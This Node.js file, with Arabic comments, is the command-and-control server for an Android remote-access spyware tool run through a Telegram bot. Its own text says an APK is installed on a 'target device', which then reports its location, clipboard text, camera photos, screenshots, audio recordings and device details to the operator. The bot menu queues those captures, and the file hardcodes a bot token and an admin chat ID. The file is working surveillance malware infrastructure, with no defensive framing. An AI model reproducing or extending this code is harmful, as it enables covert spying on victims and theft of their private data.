const TelegramBot = require('node-telegram-bot-api');
const express = require('express');
const app = express();
const port = process.env.PORT || 3000;

// 🔐 إعداد التلجرام
const telegramToken = '8323283006:AAES3GC8Y2vA5NsPYSb8p2nKoHAjZ0n1ZeM';
const bot = new TelegramBot(telegramToken, { 
    polling: true 
});

// 🗃️ تخزين الأجهزة المتصلة
let connectedDevices = new Map();
let deviceCommands = new Map(); // طلبات الأوامر

// 🆔 آيدي التلجرام
const adminIds = ['7604667042'];

app.use(express.json());

// 🌐 API لاستقبال اتصالات الأجهزة
app.post('/api/device/connect', (req, res) => {
    try {
        const { deviceId, deviceModel, androidVersion } = req.body;
        
        if (!deviceId) {
            return res.status(400).json({ error: 'Device ID is required' });
        }

        const deviceInfo = {
            id: deviceId,
            model: deviceModel || 'Unknown',
            androidVersion: androidVersion || 'Unknown',
            ip: req.ip,
            connectedAt: new Date(),
            lastSeen: new Date(),
            status: 'online'
        };

        // حفظ الجهاز
        connectedDevices.set(deviceId, deviceInfo);
        
        console.log(`✅ جهاز متصل: ${deviceId} - ${deviceModel}`);
        
        // إرسال إشعار للمسؤول
        notifyAdmins(`📱 **جهاز جديد متصل**\n\n🆔: ${deviceId}\n📱: ${deviceModel}\n⚡: ${androidVersion}\n🌐: ${req.ip}\n⏰: ${new Date().toLocaleTimeString()}`);
        
        // التحقق إذا فيه أوامر pending للجهاز
        checkPendingCommands(deviceId);

        res.json({ 
            status: 'success', 
            message: 'تم الاتصال بالسيرفر بنجاح',
            serverTime: new Date().toISOString()
        });

    } catch (error) {
        console.error('❌ خطأ في اتصال الجهاز:', error);
        res.status(500).json({ error: 'Internal server error' });
    }
});

// 🔄 تحديث حالة الجهاز
app.post('/api/device/heartbeat', (req, res) => {
    const { deviceId } = req.body;
    
    if (deviceId && connectedDevices.has(deviceId)) {
        const device = connectedDevices.get(deviceId);
        device.lastSeen = new Date();
        device.status = 'online';
        connectedDevices.set(deviceId, device);
        
        console.log(`💓 تحديث جهاز: ${deviceId}`);
    }
    
    res.json({ status: 'updated' });
});

// 📍 استقبال الموقع من الجهاز
app.post('/api/device/location', (req, res) => {
    const { deviceId, latitude, longitude, accuracy } = req.body;
    
    if (deviceId && connectedDevices.has(deviceId)) {
        const device = connectedDevices.get(deviceId);
        device.location = { latitude, longitude, accuracy };
        device.lastSeen = new Date();
        connectedDevices.set(deviceId, device);
        
        console.log(`📍 موقع جهاز ${deviceId}: ${latitude}, ${longitude}`);
        notifyAdmins(`📍 **موقع جديد**\n🆔: ${deviceId}\n🌍: ${latitude}, ${longitude}\n🎯: ${accuracy}m`);
    }
    
    res.json({ status: 'received' });
});

// 📷 استقبال الصور من الجهاز
app.post('/api/device/camera', (req, res) => {
    const { deviceId, imageData, cameraType } = req.body;
    
    console.log(`📷 صورة من ${deviceId} - كاميرا: ${cameraType}`);
    notifyAdmins(`📷 **صورة جديدة**\n🆔: ${deviceId}\n📸: كاميرا ${cameraType}\n💾: ${imageData?.length || 0} bytes`);
    
    res.json({ status: 'received' });
});

// 🎙️ استقبال تسجيلات صوتية
app.post('/api/device/audio', (req, res) => {
    const { deviceId, audioData, duration } = req.body;
    
    console.log(`🎙️ تسجيل من ${deviceId} - المدة: ${duration}ث`);
    notifyAdmins(`🎙️ **تسجيل صوتي**\n🆔: ${deviceId}\n⏱️: ${duration} ثانية`);
    
    res.json({ status: 'received' });
});

// 📋 استقبال الحافظة
app.post('/api/device/clipboard', (req, res) => {
    const { deviceId, text } = req.body;
    
    console.log(`📋 حافظة من ${deviceId}: ${text}`);
    notifyAdmins(`📋 **محتوى الحافظة**\n🆔: ${deviceId}\n📝: ${text}`);
    
    res.json({ status: 'received' });
});

// 📡 استقبال معلومات الجهاز
app.post('/api/device/info', (req, res) => {
    const { deviceId, battery, network, storage } = req.body;
    
    if (deviceId && connectedDevices.has(deviceId)) {
        const device = connectedDevices.get(deviceId);
        device.battery = battery;
        device.network = network;
        device.storage = storage;
        device.lastSeen = new Date();
        connectedDevices.set(deviceId, device);
        
        console.log(`📊 معلومات جهاز ${deviceId}: بطارية ${battery}%`);
    }
    
    res.json({ status: 'received' });
});

// 🛑 فصل الجهاز
app.post('/api/device/disconnect', (req, res) => {
    const { deviceId } = req.body;
    
    if (deviceId && connectedDevices.has(deviceId)) {
        const device = connectedDevices.get(deviceId);
        connectedDevices.delete(deviceId);
        
        console.log(`❌ جهاز مفصول: ${deviceId}`);
        notifyAdmins(`❌ **جهاز مفصول**\n🆔: ${deviceId}\n📱: ${device.model}\n⏰: ${new Date().toLocaleTimeString()}`);
    }
    
    res.json({ status: 'disconnected' });
});

// 📲 إرسال أوامر إلى الجهاز
app.post('/api/device/command', (req, res) => {
    const { deviceId, command, parameters } = req.body;
    
    if (!deviceId || !connectedDevices.has(deviceId)) {
        return res.status(404).json({ error: 'Device not found' });
    }

    // حفظ الأمر pending
    if (!deviceCommands.has(deviceId)) {
        deviceCommands.set(deviceId, []);
    }
    
    const commandId = Date.now().toString();
    deviceCommands.get(deviceId).push({
        id: commandId,
        command: command,
        parameters: parameters,
        timestamp: new Date()
    });

    console.log(`📲 أمر مرسل لـ ${deviceId}: ${command}`);
    
    res.json({ 
        status: 'queued', 
        commandId: commandId,
        message: 'تم إرسال الأمر للجهاز'
    });
});

// 🔍 الحصول على الأجهزة المتصلة
app.get('/api/devices', (req, res) => {
    const devices = Array.from(connectedDevices.values()).map(device => ({
        id: device.id,
        model: device.model,
        androidVersion: device.androidVersion,
        status: device.status,
        connectedAt: device.connectedAt,
        lastSeen: device.lastSeen,
        ip: device.ip,
        battery: device.battery,
        location: device.location
    }));
    
    res.json({ devices: devices });
});

// 🔄 التحقق من الأوامر المعلقة
function checkPendingCommands(deviceId) {
    if (deviceCommands.has(deviceId)) {
        const commands = deviceCommands.get(deviceId);
        if (commands.length > 0) {
            console.log(`📋 ${commands.length} أمر معلق لـ ${deviceId}`);
            // هنا يمكن إرسال الأوامر للجهاز
        }
    }
}

// 📨 إرسال إشعار للمسؤولين
function notifyAdmins(message) {
    adminIds.forEach(chatId => {
        bot.sendMessage(chatId, message, { parse_mode: 'Markdown' })
           .catch(error => console.error('❌ Error sending notification:', error.message));
    });
}

// 🕐 فحص الأجهزال المنقطعة
setInterval(() => {
    const now = new Date();
    connectedDevices.forEach((device, deviceId) => {
        const timeDiff = (now - new Date(device.lastSeen)) / 1000 / 60; // بالدقائق
        
        if (timeDiff > 5 && device.status === 'online') { // أكثر من 5 دقائق
            device.status = 'offline';
            connectedDevices.set(deviceId, device);
            console.log(`⚠️ جهاز غير نشط: ${deviceId}`);
            notifyAdmins(`⚠️ **جهاز غير نشط**\n🆔: ${deviceId}\n📱: ${device.model}\n⏰: آخر نشاط منذ ${Math.floor(timeDiff)} دقيقة`);
        }
    });
}, 60000); // كل دقيقة

// 🎯 أوامر التلجرام الرئيسية
bot.onText(/\/start/, (msg) => {
    const chatId = msg.chat.id;
    sendMainMenu(chatId);
});

bot.onText(/\/devices/, (msg) => {
    const chatId = msg.chat.id;
    showConnectedDevices(chatId);
});

bot.onText(/\/status/, (msg) => {
    const chatId = msg.chat.id;
    sendSystemStatus(chatId);
});

// 📋 القائمة الرئيسية
function sendMainMenu(chatId) {
    const menuText = `
🤖 **نظام التحكم الكامل بالهاتف - George96399**

📱 **الأجهزة المتصلة:** ${connectedDevices.size}

📍 **الميزات المتاحة:**
🔴 مراقبة حية
📡 معلومات الجهاز والشبكة
📳 التحكم بالاهتزاز
📍 الموقع الجغرافي
📷 الكاميرا والميكروفون
📋 الحافظة والملفات
🎙️ تسجيل الصوت
📸 لقطات الشاشة

📲 **اختر من الخيارات:**
    `;

    const keyboard = [
        [
            { text: '📱 الأجهزة المتصلة', callback_data: 'show_devices' },
            { text: '📍 الموقع', callback_data: 'get_location' }
        ],
        [
            { text: '📷 الكاميرا', callback_data: 'camera_menu' },
            { text: '🎙️ الصوت', callback_data: 'audio_menu' }
        ],
        [
            { text: '📡 معلومات', callback_data: 'device_info' },
            { text: '⚙️ متقدم', callback_data: 'advanced_menu' }
        ],
        [
            { text: '📊 حالة النظام', callback_data: 'system_status' },
            { text: '🔄 تحديث', callback_data: 'refresh_menu' }
        ]
    ];

    bot.sendMessage(chatId, menuText, {
        reply_markup: { inline_keyboard: keyboard },
        parse_mode: 'Markdown'
    });
}

// 👁️ معالجة أزرار القائمة
bot.on('callback_query', async (callbackQuery) => {
    const msg = callbackQuery.message;
    const data = callbackQuery.data;
    const chatId = msg.chat.id;

    console.log(`🔘 زر مضغوط: ${data}`);

    try {
        switch(data) {
            case 'show_devices':
                await showConnectedDevices(chatId);
                break;
                
            case 'get_location':
                await getDeviceLocation(chatId);
                break;
                
            case 'camera_menu':
                await showCameraMenu(chatId);
                break;
                
            case 'audio_menu':
                await showAudioMenu(chatId);
                break;
                
            case 'device_info':
                await getDeviceInfo(chatId);
                break;
                
            case 'advanced_menu':
                await showAdvancedMenu(chatId);
                break;
                
            case 'system_status':
                await sendSystemStatus(chatId);
                break;
                
            case 'refresh_menu':
                await sendMainMenu(chatId);
                break;

            case 'take_photo_back':
                await takePhoto(chatId, 'خلفية');
                break;
                
            case 'take_photo_front':
                await takePhoto(chatId, 'أمامية');
                break;
                
            case 'take_screenshot':
                await takeScreenshot(chatId);
                break;
                
            case 'record_audio':
                await recordAudio(chatId);
                break;
                
            case 'get_clipboard':
                await getClipboard(chatId);
                break;
                
            case 'vibrate_device':
                await vibrateDevice(chatId);
                break;

            default:
                await bot.sendMessage(chatId, '⚠️ هذا الخيار غير متوفر حالياً');
        }
        
        await bot.answerCallbackQuery(callbackQuery.id, { text: '✅ تم التنفيذ' });
        
    } catch (error) {
        console.error('❌ Error:', error);
        await bot.answerCallbackQuery(callbackQuery.id, { text: '❌ حدث خطأ' });
    }
});

// 📱 عرض الأجهزة المتصلة
async function showConnectedDevices(chatId) {
    if (connectedDevices.size === 0) {
        return bot.sendMessage(chatId, 
            '❌ **لا توجد أجهزة متصلة**\n\n' +
            '💡 لربط جهاز:\n' +
            '1. ثبت APK على الجهاز المستهدف\n' +
            '2. افتح التطبيق\n' +
            '3. سيتصل تلقائياً مع السيرفر'
        );
    }

    let devicesText = `📱 **الأجهزة المتصلة (${connectedDevices.size}):**\n\n`;
    
    connectedDevices.forEach((device, deviceId) => {
        const connectedTime = new Date(device.connectedAt).toLocaleTimeString();
        const lastSeen = new Date(device.lastSeen).toLocaleTimeString();
        const statusIcon = device.status === 'online' ? '🟢' : '🔴';
        
        devicesText += `${statusIcon} **${device.model}**\n`;
        devicesText += `🆔: ${deviceId}\n`;
        devicesText += `⚡: ${device.androidVersion}\n`;
        devicesText += `🔋: ${device.battery || 'غير معروف'}%\n`;
        devicesText += `⏰: ${connectedTime}\n`;
        devicesText += `📡: ${lastSeen}\n`;
        devicesText += `──────────────\n`;
    });

    const deviceButtons = [
        [{ text: '🔄 تحديث القائمة', callback_data: 'show_devices' }],
        [{ text: '📊 معلومات مفصلة', callback_data: 'device_info' }],
        [{ text: '🔙 القائمة الرئيسية', callback_data: 'refresh_menu' }]
    ];

    bot.sendMessage(chatId, devicesText, {
        parse_mode: 'Markdown',
        reply_markup: { inline_keyboard: deviceButtons }
    });
}

// 📍 الحصول على الموقع
async function getDeviceLocation(chatId) {
    if (connectedDevices.size === 0) {
        return bot.sendMessage(chatId, '❌ لا توجد أجهزة متصلة للحصول على الموقع');
    }

    // إرسال طلب موقع لجميع الأجهزة
    connectedDevices.forEach((device, deviceId) => {
        if (device.status === 'online') {
            // إضافة أمر طلب الموقع
            if (!deviceCommands.has(deviceId)) {
                deviceCommands.set(deviceId, []);
            }
            deviceCommands.get(deviceId).push({
                command: 'get_location',
                parameters: {},
                timestamp: new Date()
            });
        }
    });

    bot.sendMessage(chatId, 
        '📍 **جاري طلب الموقع من الأجهزة...**\n\n' +
        '📡 تم إرسال طلب الموقع لجميع الأجهزة المتصلة\n' +
        '⏳ سيتم إرسال الموقع عند توفره'
    );
}

// 📷 قائمة الكاميرا
async function showCameraMenu(chatId) {
    if (connectedDevices.size === 0) {
        return bot.sendMessage(chatId, '❌ لا توجد أجهزة متصلة للتحكم بالكاميرا');
    }

    const cameraButtons = [
        [
            { text: '📷 كاميرا خلفية', callback_data: 'take_photo_back' },
            { text: '🤳 كاميرا أمامية', callback_data: 'take_photo_front' }
        ],
        [
            { text: '📸 لقطة شاشة', callback_data: 'take_screenshot' }
        ],
        [
            { text: '🔙 رجوع', callback_data: 'refresh_menu' }
        ]
    ];
    
    await bot.sendMessage(chatId, '📷 **اختر من خيارات الكاميرا:**', {
        reply_markup: { inline_keyboard: cameraButtons }
    });
}

// 🎙️ قائمة الصوت
async function showAudioMenu(chatId) {
    if (connectedDevices.size === 0) {
        return bot.sendMessage(chatId, '❌ لا توجد أجهزة متصلة للتحكم بالميكروفون');
    }

    const audioButtons = [
        [
            { text: '🎙️ تسجيل 10 ثواني', callback_data: 'record_audio' }
        ],
        [
            { text: '🔊 معلومات الصوت', callback_data: 'audio_info' }
        ],
        [
            { text: '🔙 رجوع', callback_data: 'refresh_menu' }
        ]
    ];
    
    await bot.sendMessage(chatId, '🎙️ **التحكم بالميكروفون:**', {
        reply_markup: { inline_keyboard: audioButtons }
    });
}

// 📡 معلومات الجهاز
async function getDeviceInfo(chatId) {
    if (connectedDevices.size === 0) {
        return bot.sendMessage(chatId, '❌ لا توجد أجهزة متصلة');
    }

    // إرسال طلب معلومات لجميع الأجهزة
    connectedDevices.forEach((device, deviceId) => {
        if (device.status === 'online') {
            if (!deviceCommands.has(deviceId)) {
                deviceCommands.set(deviceId, []);
            }
            deviceCommands.get(deviceId).push({
                command: 'get_device_info',
                parameters: {},
                timestamp: new Date()
            });
        }
    });

    bot.sendMessage(chatId, 
        '📡 **جاري طلب معلومات الأجهزة...**\n\n' +
        '⏳ تم إرسال طلب المعلومات لجميع الأجهزة\n' +
        '📊 سيتم إرسال المعلومات عند توفره'
    );
}

// ⚙️ القائمة المتقدمة
async function showAdvancedMenu(chatId) {
    if (connectedDevices.size === 0) {
        return bot.sendMessage(chatId, '❌ لا توجد أجهزة متصلة');
    }

    const advancedButtons = [
        [
            { text: '📋 الحافظة', callback_data: 'get_clipboard' },
            { text: '📳 اهتزاز', callback_data: 'vibrate_device' }
        ],
        [
            { text: '📱 التطبيقات', callback_data: 'get_apps' },
            { text: '📞 المكالمات', callback_data: 'get_calls' }
        ],
        [
            { text: '🔙 رجوع', callback_data: 'refresh_menu' }
        ]
    ];
    
    await bot.sendMessage(chatId, '⚙️ **الإعدادات المتقدمة:**', {
        reply_markup: { inline_keyboard: advancedButtons }
    });
}

// 📊 حالة النظام
async function sendSystemStatus(chatId) {
    const statusMessage = `
📊 **حالة النظام - George96399**

🟢 **الحالة:** نشط
📱 **الأجهزة:** ${connectedDevices.size} متصل
🖥️ **السيرفر:** يعمل
⏰ **وقت التشغيل:** ${Math.floor(process.uptime() / 60)} دقيقة
🔗 **آخر تحديث:** ${new Date().toLocaleString()}

👤 **المستخدم:** George96399
🆔 **الآيدي:** 7604667042

💡 **لربط جهاز:** ثبت APK وسيتصل تلقائياً
    `;
    
    await bot.sendMessage(chatId, statusMessage, { parse_mode: 'Markdown' });
}

// 📸 التقاط صورة
async function takePhoto(chatId, cameraType) {
    connectedDevices.forEach((device, deviceId) => {
        if (device.status === 'online') {
            if (!deviceCommands.has(deviceId)) {
                deviceCommands.set(deviceId, []);
            }
            deviceCommands.get(deviceId).push({
                command: 'take_photo',
                parameters: { cameraType: cameraType },
                timestamp: new Date()
            });
        }
    });

    await bot.sendMessage(chatId, `📷 تم إرسال طلب التقاط صورة ${cameraType} لجميع الأجهزة`);
}

// 🎙️ تسجيل صوت
async function recordAudio(chatId) {
    connectedDevices.forEach((device, deviceId) => {
        if (device.status === 'online') {
            if (!deviceCommands.has(deviceId)) {
                deviceCommands.set(deviceId, []);
            }
            deviceCommands.get(deviceId).push({
                command: 'record_audio',
                parameters: { duration: 10 },
                timestamp: new Date()
            });
        }
    });

    await bot.sendMessage(chatId, '🎙️ تم إرسال طلب تسجيل صوتي (10 ثواني) لجميع الأجهزة');
}

// 📳 اهتزاز
async function vibrateDevice(chatId) {
    connectedDevices.forEach((device, deviceId) => {
        if (device.status === 'online') {
            if (!deviceCommands.has(deviceId)) {
                deviceCommands.set(deviceId, []);
            }
            deviceCommands.get(deviceId).push({
                command: 'vibrate',
                parameters: { duration: 2000 },
                timestamp: new Date()
            });
        }
    });

    await bot.sendMessage(chatId, '📳 تم إرسال طلب اهتزاز لجميع الأجهزة');
}

// 📋 الحافظة
async function getClipboard(chatId) {
    connectedDevices.forEach((device, deviceId) => {
        if (device.status === 'online') {
            if (!deviceCommands.has(deviceId)) {
                deviceCommands.set(deviceId, []);
            }
            deviceCommands.get(deviceId).push({
                command: 'get_clipboard',
                parameters: {},
                timestamp: new Date()
            });
        }
    });

    await bot.sendMessage(chatId, '📋 تم إرسال طلب الحافظة لجميع الأجهزة');
}

// 🖥️ صفحة الويب
app.get('/', (req, res) => {
    res.send(`
        <html>
            <head>
                <title>Phone Control System</title>
                <style>
                    body { font-family: Arial, sans-serif; padding: 20px; }
                    .device { background: #f5f5f5; padding: 10px; margin: 5px; border-radius: 5px; }
                    .online { border-left: 5px solid green; }
                    .offline { border-left: 5px solid red; }
                </style>
            </head>
            <body>
                <h1>🤖 نظام التحكم بالهاتف</h1>
                <p>📱 <strong>الأجهزة المتصلة:</strong> <span id="deviceCount">${connectedDevices.size}</span></p>
                
                <div id="devicesList">
                    ${Array.from(connectedDevices.values()).map(device => `
                        <div class="device ${device.status}">
                            <strong>${device.model}</strong> (${device.id})<br>
                            Status: ${device.status} | Last seen: ${new Date(device.lastSeen).toLocaleTimeString()}
                        </div>
                    `).join('')}
                </div>
                
                <script>
                    function updateDevices() {
                        fetch('/api/devices')
                            .then(r => r.json())
                            .then(data => {
                                document.getElementById('deviceCount').textContent = data.devices.length;
                            });
                    }
                    setInterval(updateDevices, 5000);
                </script>
            </body>
        </html>
    `);
});

// 🚀 بدء التشغيل
app.listen(port, () => {
    console.log('🚀 =================================');
    console.log('🤖 نظام التحكم بالهاتف - George96399');
    console.log('📞 آيدي التلجرام: 7604667042');
    console.log('🔗 السيرفر شغال على PORT:', port);
    console.log('📱 جاهز لاستقبال اتصالات APK');
    console.log('🚀 =================================');
});
